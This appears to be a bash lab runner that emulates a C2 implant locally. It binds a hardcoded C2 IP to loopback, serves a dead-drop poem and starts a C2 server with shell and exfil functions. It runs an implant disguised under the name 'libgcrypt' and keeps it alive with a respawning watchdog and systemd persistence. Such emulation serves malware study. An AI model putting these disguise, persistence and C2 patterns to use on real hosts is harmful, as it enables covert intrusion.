#!/usr/bin/env bash
# PoeLLM-implant lab runner for Kali Linux (safe stand-in implant).
#
# Wires the whole chain locally so you can watch the real behaviour offline:
#   1. alias the resolved C2 (92.119.165.74) onto lo (so the beacon is local)
#   2. serve the dead-drop poem on 127.0.0.1:8081
#   3. start the companion C2 (beacon/shell/update/exfil)
#   4. run the implant loop, pointed at the local dead drop
#
# Subcommands:
#   (none) | fg   foreground: drop box + C2 + implant (Ctrl-C stops)
#   bg            background: drop box + C2 + implant watchdog, fully detached
#   supervise     run under systemd (see persist.sh): servers bg, implant fg
#   stop          stop everything started by `bg`
#   status        show what is currently running
#   resolve       print the resolved C2 and exit
set -euo pipefail
cd "$(dirname "$0")"

C2="92.119.165.74"                                   # from the published poem
SUPPORT="http://127.0.0.1:8081/ejejejdfbbebe/nodejs.org/refs/heads/main/static/dash.css"
LOG_DIR="./logs"; RUN_DIR="./run"
mkdir -p "$LOG_DIR" "$RUN_DIR"

say() { echo "[*] $*"; }

need_lo_alias() {
  if ip -o addr show dev lo | grep -q "$C2/32"; then
    say "$C2 already on lo"
  else
    say "aliasing $C2 onto lo (needs sudo)"
    sudo ip addr add "$C2/32" dev lo
  fi
}

start_servers() {
  for n in dropbox c2; do
    [ -f "$RUN_DIR/$n.pid" ] && kill "$(cat "$RUN_DIR/$n.pid")" 2>/dev/null || true
  done
  setsid nohup python3 dropbox_server.py >>"$LOG_DIR/dropbox.log" 2>&1 &
  echo $! > "$RUN_DIR/dropbox.pid"
  setsid nohup python3 c2_server.py       >>"$LOG_DIR/c2.log" 2>&1 &
  echo $! > "$RUN_DIR/c2.pid"
  say "drop box -> $LOG_DIR/dropbox.log    C2 -> $LOG_DIR/c2.log"
}

case "${1:-fg}" in
  resolve)
    need_lo_alias
    SUPPORT_URL="$SUPPORT" ./libgcrypt --resolve-only
    ;;

  fg)
    need_lo_alias
    python3 dropbox_server.py & DPB=$!
    python3 c2_server.py       & C2P=$!
    trap 'kill $DPB $C2P 2>/dev/null || true' EXIT
    sleep 1
    say "running implant (Ctrl-C to stop)"
    SUPPORT_URL="$SUPPORT" ./libgcrypt --loop --interval "${INTERVAL:-5}" --jitter 1
    ;;

  bg)
    need_lo_alias
    start_servers
    setsid nohup ./watchdog.sh >/dev/null 2>&1 &
    echo $! > "$RUN_DIR/watchdog.pid"
    say "implant watchdog started (pid $(cat "$RUN_DIR/watchdog.pid"))"
    say "it respawns the implant if it is killed; log -> $LOG_DIR/implant.log"
    say "stop everything with:  ./run-in-kali.sh stop"
    ;;

  supervise)                # used by systemd via persist.sh
    need_lo_alias
    start_servers
    say "systemd mode: implant in foreground, servers in background"
    exec env SUPPORT_URL="$SUPPORT" ./libgcrypt --loop --interval "${INTERVAL:-5}" --jitter 1
    ;;

  stop)
    for n in watchdog c2 dropbox; do
      f="$RUN_DIR/$n.pid"
      [ -f "$f" ] && kill "$(cat "$f")" 2>/dev/null || true
      rm -f "$f"
    done
    pkill -f "libgcrypt --loop"  2>/dev/null || true
    pkill -f "watchdog.sh"       2>/dev/null || true
    pkill -f "dropbox_server.py" 2>/dev/null || true
    pkill -f "c2_server.py"      2>/dev/null || true
    say "stopped"
    ;;

  status)
    pgrep -af "libgcrypt --loop|watchdog.sh|dropbox_server.py|c2_server.py" || echo "(nothing running)"
    ;;

  *)
    echo "usage: $0 {fg|bg|supervise|stop|status|resolve}"; exit 2;;
esac
